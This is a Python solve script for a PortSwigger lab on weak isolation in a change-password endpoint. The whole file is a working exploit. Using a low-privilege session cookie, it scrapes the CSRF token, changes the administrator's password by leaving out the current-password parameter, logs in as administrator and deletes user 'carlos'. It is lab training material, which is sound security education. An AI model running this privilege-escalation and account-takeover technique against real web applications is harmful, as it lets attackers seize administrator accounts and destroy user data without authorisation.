#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Weak isolation on dual-use endpoint.

The change-password endpoint only checks current-password if the parameter
is present. Omitting it and setting username=administrator bypasses the check.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def change_admin_password(lab, session_cookie, new_password="hacked"):
    s = requests.Session()
    s.cookies.set("session", session_cookie)
    s.verify = False

    # Get CSRF token from account page
    r = s.get(f"{lab}/my-account")
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if not csrf:
        print("[-] CSRF token not found.")
        return False
    csrf_token = csrf.group(1)

    # Change administrator's password — omit current-password entirely
    r = s.post(f"{lab}/my-account/change-password", data={
        "csrf": csrf_token,
        "username": "administrator",
        "new-password-1": new_password,
        "new-password-2": new_password,
    })
    print(f"[*] Change password status: {r.status_code}")
    return True


def delete_carlos(lab, admin_session):
    s = requests.Session()
    s.cookies.set("session", admin_session)
    s.verify = False

    r = s.get(f"{lab}/admin")
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if not csrf:
        print("[-] CSRF not found on admin page — check login.")
        return
    s.get(f"{lab}/admin/delete", params={"username": "carlos", "csrf": csrf.group(1)})
    print("[+] Carlos deleted — lab solved!")


def login(lab, username, password):
    s = requests.Session()
    s.verify = False
    r = s.get(f"{lab}/login")
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if not csrf:
        return None
    s.post(f"{lab}/login", data={
        "csrf": csrf.group(1),
        "username": username,
        "password": password,
    })
    return s.cookies.get("session")


def main():
    parser = argparse.ArgumentParser(
        description="Solve Weak Isolation on Dual-Use Endpoint lab"
    )
    parser.add_argument("lab_url")
    parser.add_argument("session", help="wiener's session cookie")
    parser.add_argument("--new-password", default="hacked")
    args = parser.parse_args()

    lab = args.lab_url.rstrip("/")

    print("[*] Changing administrator password...")
    if change_admin_password(lab, args.session, args.new_password):
        print(f"[+] Password changed to '{args.new_password}'. Logging in as administrator...")
        admin_session = login(lab, "administrator", args.new_password)
        if admin_session:
            print("[+] Logged in as administrator.")
            delete_carlos(lab, admin_session)
        else:
            print("[-] Login as administrator failed.")


if __name__ == "__main__":
    main()
